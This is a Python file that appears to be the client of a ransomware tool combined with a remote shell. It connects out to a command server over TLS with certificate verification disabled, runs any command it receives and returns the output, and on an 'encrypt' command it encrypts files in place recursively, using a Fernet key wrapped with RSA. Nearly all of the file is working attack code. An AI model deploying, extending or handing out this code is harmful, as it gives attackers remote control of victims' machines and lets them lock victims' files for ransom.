import os
import ssl
import sys
import socket
import subprocess
import shlex
from pathlib import Path

from cryptography.hazmat.backends import default_backend
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives import hashes
from cryptography.fernet import Fernet

from decrypt import BASE_DIR

SERVER_ADDR = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
SERVER_PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 5000

BASE_DIR = Path.resolve(Path(__file__)).parent
PUBLIC_KEY_PATH = BASE_DIR / "certs" / "public.key"

context = ssl.create_default_context(capath="./certs")
# for self singed
context.check_hostname = False
context.verify_mode = ssl.CERT_NONE


class Ransom:
    def __init__(self, public_key_path: str):
        self.symmetric = Fernet.generate_key()
        self.fernet = Fernet(self.symmetric)
        self.public = self._load_public_key(public_key_path)
        self.encrypted_symmetric = self._encrypt_symmetric()

    def _load_public_key(self, key_path: str):
        with open(key_path, "rb") as key:
            return serialization.load_pem_public_key(
                key.read(), backend=default_backend()
            )

    def _encrypt_symmetric(self):
        return self.public.encrypt(
            self.symmetric,
            padding.OAEP(
                mgf=padding.MGF1(algorithm=hashes.SHA256()),
                algorithm=hashes.SHA256(),
                label=None,
            ),
        )

    def get_encrypted_symmetric(self, path_to_save: str = "encrypted_symmetric.bin"):
        with open(path_to_save, "wb") as file:
            file.write(self.encrypted_symmetric)
        return f"[*] Key saved to {path_to_save} (in base64: {self.encrypted_symmetric.hex()})\n"

    def _encrypt_file(self, file_path: str):
        try:
            with open(file_path, "rb") as file:
                data = file.read()
                encrypted_data = self.fernet.encrypt(data)
            with open(file_path, "wb") as file:
                file.write(encrypted_data)
            return f"[*] {file_path} encrypted successfully"
        except Exception as e:
            return f"[!] Failed {file_path} - {str(e)}"

    def encrypt(self, path):
        result = ""
        if os.path.isfile(path):
            result += self._encrypt_file(path)
        elif os.path.isdir(path):
            for root, dirs, files in os.walk(path):
                for file in files:
                    full_path = os.path.join(root, file)
                    result += self._encrypt_file(full_path)
        else:
            result = f"[!] Path not found: {path}"
        return result

    def cleanup(self):
        # cleanup keys in memory
        self.symmetric = Fernet.generate_key()
        self.fernet = Fernet(self.symmetric)


def run_client():
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as client:
        ransomware = None
        client.connect((SERVER_ADDR, SERVER_PORT))

        with context.wrap_socket(client) as secure_client:
            print("[*] Connected to server")

            while True:
                # send prompt
                prompt = f"{os.getlogin()}:{os.getcwd()}> "
                # secure_client.send(prompt.encode())

                cmd = secure_client.recv(4096).decode("utf-8").strip()

                if not cmd:
                    continue

                # exit if cmd is 'quit'
                if cmd == "quit":
                    break

                if cmd.startswith("encrypt"):
                    parts = cmd.split(maxsplit=1)
                    if len(parts) < 2:
                        response = "Usage: encrypt <path>\n"
                    else:
                        if ransomware is None:
                            ransomware = Ransom(PUBLIC_KEY_PATH)
                            response = ransomware.get_encrypted_symmetric()
                        else:
                            response = ""
                        response += ransomware.encrypt(parts[1])
                        ransomware.cleanup()
                    secure_client.send(response.encode())
                    continue

                # cd with os.chdir
                if cmd.startswith("cd"):
                    try:
                        os.chdir(cmd[3:])
                        secure_client.send(f"[*] Changed: {os.getcwd()}\n\r".encode())
                    except Exception as e:
                        secure_client.send(f"[!] Error change dir: {e}".encode())
                    continue

                # execution other commands
                try:
                    cmd_args = shlex.split(cmd)
                    proc = subprocess.Popen(
                        cmd_args, stdout=subprocess.PIPE, stderr=subprocess.PIPE
                    )
                    stdout, stderr = proc.communicate()

                    if stdout or stderr:
                        secure_client.send(stdout + stderr)
                    else:
                        secure_client.send(
                            "[*] Command executed (no output)\n".encode()
                        )

                except Exception as e:
                    secure_client.send(f"{e}\n\r".encode("utf-8"))

            # closing connection
            secure_client.send("[*] Connection closed\n\r".encode("utf-8"))


if __name__ == "__main__":
    run_client()
